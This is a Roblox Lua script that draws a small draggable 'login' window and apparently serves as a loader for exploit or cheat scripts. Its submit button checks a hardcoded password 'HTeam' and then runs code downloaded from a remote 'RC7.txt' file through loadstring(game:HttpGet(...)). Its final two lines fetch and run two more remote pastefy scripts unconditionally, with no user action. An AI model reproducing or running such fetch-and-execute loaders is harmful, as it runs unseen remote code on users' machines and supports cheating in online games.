
local _ScreenGui = Instance.new('ScreenGui')
local _Frame = Instance.new('Frame')
local _ImageLabel = Instance.new('ImageLabel')
local _ImageLabel2 = Instance.new('ImageLabel')
local _TextButton = Instance.new('TextButton')
local _TextBox = Instance.new('TextBox')
local _TextBox2 = Instance.new('TextBox')
local _TextButton2 = Instance.new('TextButton')

_ScreenGui.Name = 'login'
_ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
_ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
_ScreenGui.ResetOnSpawn = false
_Frame.Parent = _ScreenGui
_Frame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_Frame.BorderColor3 = Color3.fromRGB(0, 0, 0)
_Frame.BorderSizePixel = 0
_Frame.Position = UDim2.new(0.277665585, 0, 0.217315719, 0)
_Frame.Size = UDim2.new(0, 477, 0, 308)
_ImageLabel.Name = '1'
_ImageLabel.Parent = _Frame
_ImageLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_ImageLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
_ImageLabel.BorderSizePixel = 0
_ImageLabel.Position = UDim2.new(0, 0, 0.0610862821, 0)
_ImageLabel.Size = UDim2.new(0, 477, 0, 289)
_ImageLabel.Image = 'rbxassetid://88774550471849'
_ImageLabel2.Parent = _Frame
_ImageLabel2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_ImageLabel2.BackgroundTransparency = 1
_ImageLabel2.BorderColor3 = Color3.fromRGB(0, 0, 0)
_ImageLabel2.BorderSizePixel = 0
_ImageLabel2.Size = UDim2.new(0, 22, 0, 18)
_ImageLabel2.Image = 'rbxassetid://103438342379352'
_TextButton.Name = 'CloseButton'
_TextButton.Parent = _Frame
_TextButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.BackgroundTransparency = 1
_TextButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
_TextButton.BorderSizePixel = 0
_TextButton.Position = UDim2.new(0.926624715, 0, 0, 0)
_TextButton.Size = UDim2.new(0, 35, 0, 18)
_TextButton.Font = Enum.Font.SourceSans
_TextButton.Text = 'x'
_TextButton.TextColor3 = Color3.fromRGB(0, 0, 0)
_TextButton.TextSize = 21
_TextBox.Name = 'Neww'
_TextBox.Parent = _Frame
_TextBox.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextBox.BackgroundTransparency = 1
_TextBox.BorderColor3 = Color3.fromRGB(0, 0, 0)
_TextBox.BorderSizePixel = 0
_TextBox.Position = UDim2.new(0.111111112, 0, 0.353896111, 0)
_TextBox.Size = UDim2.new(0, 141, 0, 18)
_TextBox.Font = Enum.Font.SourceSans
_TextBox.Text = ''
_TextBox.TextColor3 = Color3.fromRGB(255, 205, 5)
_TextBox.TextSize = 14
_TextBox2.Name = 'Poal'
_TextBox2.Parent = _Frame
_TextBox2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextBox2.BackgroundTransparency = 1
_TextBox2.BorderColor3 = Color3.fromRGB(0, 0, 0)
_TextBox2.BorderSizePixel = 0
_TextBox2.Position = UDim2.new(0.113207549, 0, 0.431818187, 0)
_TextBox2.Size = UDim2.new(0, 140, 0, 16)
_TextBox2.Font = Enum.Font.SourceSans
_TextBox2.Text = ''
_TextBox2.TextColor3 = Color3.fromRGB(255, 186, 25)
_TextBox2.TextSize = 14
_TextButton2.Name = 'Submit'
_TextButton2.Parent = _Frame
_TextButton2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.BackgroundTransparency = 1
_TextButton2.BorderColor3 = Color3.fromRGB(0, 0, 0)
_TextButton2.BorderSizePixel = 0
_TextButton2.Position = UDim2.new(0.165618449, 0, 0.509740233, 0)
_TextButton2.Size = UDim2.new(0, 88, 0, 15)
_TextButton2.Font = Enum.Font.SourceSans
_TextButton2.Text = ''
_TextButton2.TextColor3 = Color3.fromRGB(0, 0, 0)
_TextButton2.TextSize = 14

local function v18()
    local _Parent = Instance.new('LocalScript', _Frame).Parent
    local u10 = false
    local u11 = nil
    local u12 = nil
    local u13 = nil

    _Parent.InputBegan:Connect(function(p14)
        if p14.UserInputType == Enum.UserInputType.MouseButton1 or p14.UserInputType == Enum.UserInputType.Touch then
            u10 = true
            u12 = p14.Position
            u13 = _Parent.Position

            p14.Changed:Connect(function()
                if p14.UserInputState == Enum.UserInputState.End then
                    u10 = false
                end
            end)
        end
    end)
    _Parent.InputChanged:Connect(function(p15)
        if p15.UserInputType == Enum.UserInputType.MouseMovement or p15.UserInputType == Enum.UserInputType.Touch then
            u11 = p15
        end
    end)
    game:GetService('UserInputService').InputChanged:Connect(function(p16)
        if p16 == u11 and u10 then
            local v17 = p16.Position - u12

            _Parent.Position = UDim2.new(u13.X.Scale, u13.X.Offset + v17.X, u13.Y.Scale, u13.Y.Offset + v17.Y)
        end
    end)
end

coroutine.wrap(v18)()

local function v22()
    local _Parent2 = Instance.new('LocalScript', _TextButton).Parent
    local _Parent3 = _Parent2.Parent.Parent

    local function v21()
        _Parent3:Destroy()
        print("ScreenGui 'login' \u{443}\u{434}\u{430}\u{43b}\u{435}\u{43d}")
    end

    _Parent2.MouseButton1Click:Connect(v21)
    _Parent2.TouchTap:Connect(v21)
end

coroutine.wrap(v22)()

local function v27()
    local _Parent4 = Instance.new('LocalScript', _TextBox).Parent

    local function v24()
        _Parent4.TextSize = 14
    end

    (function()
        _Parent4.ClipsDescendants = true
        _Parent4.TextScaled = false
        _Parent4.TextWrapped = true
        _Parent4.TextXAlignment = Enum.TextXAlignment.Left
        _Parent4.TextYAlignment = Enum.TextYAlignment.Top

        local _UIPadding = Instance.new('UIPadding')

        _UIPadding.PaddingLeft = UDim.new(0, 5)
        _UIPadding.PaddingRight = UDim.new(0, 5)
        _UIPadding.PaddingTop = UDim.new(0, 5)
        _UIPadding.PaddingBottom = UDim.new(0, 5)
        _UIPadding.Parent = _Parent4

        print('TextBox \u{43d}\u{430}\u{441}\u{442}\u{440}\u{43e}\u{435}\u{43d} \u{434}\u{43b}\u{44f} \u{43e}\u{431}\u{440}\u{435}\u{437}\u{430}\u{43d}\u{438}\u{44f} \u{442}\u{435}\u{43a}\u{441}\u{442}\u{430}')
    end)()
    v24()

    local v26 = _Parent4

    _Parent4.GetPropertyChangedSignal(v26, 'Text'):Connect(function() end)
end

coroutine.wrap(v27)()

local function v28()
    Instance.new('LocalScript', _TextBox2)
    print('Hello world!')
end

coroutine.wrap(v28)()

local function v35()
    local _Parent5 = Instance.new('LocalScript', _TextButton2).Parent
    local _Parent6 = _Parent5.Parent
    local _Poal = _Parent6.Poal
    local _Parent7 = _Parent6.Parent

    local function u33()
        if _Poal.Text ~= 'HTeam' then
            _Poal.Text = 'Incorrect'
        else
            _Parent7:Destroy()
            loadstring(game:HttpGet('https://fromhatai.neocities.org/Private/RC7.txt'))()
        end
    end

    _Parent5.MouseButton1Click:Connect(u33)
    _Parent5.TouchTap:Connect(u33)
    _Poal.FocusLost:Connect(function(p34)
        if p34 then
            u33()
        end
    end)
end

coroutine.wrap(v35)()
loadstring(game:HttpGet('https://pastefy.app/JmU47SWu/raw'))()
loadstring(game:HttpGet('https://pastefy.app/vxDggNns/raw'))()
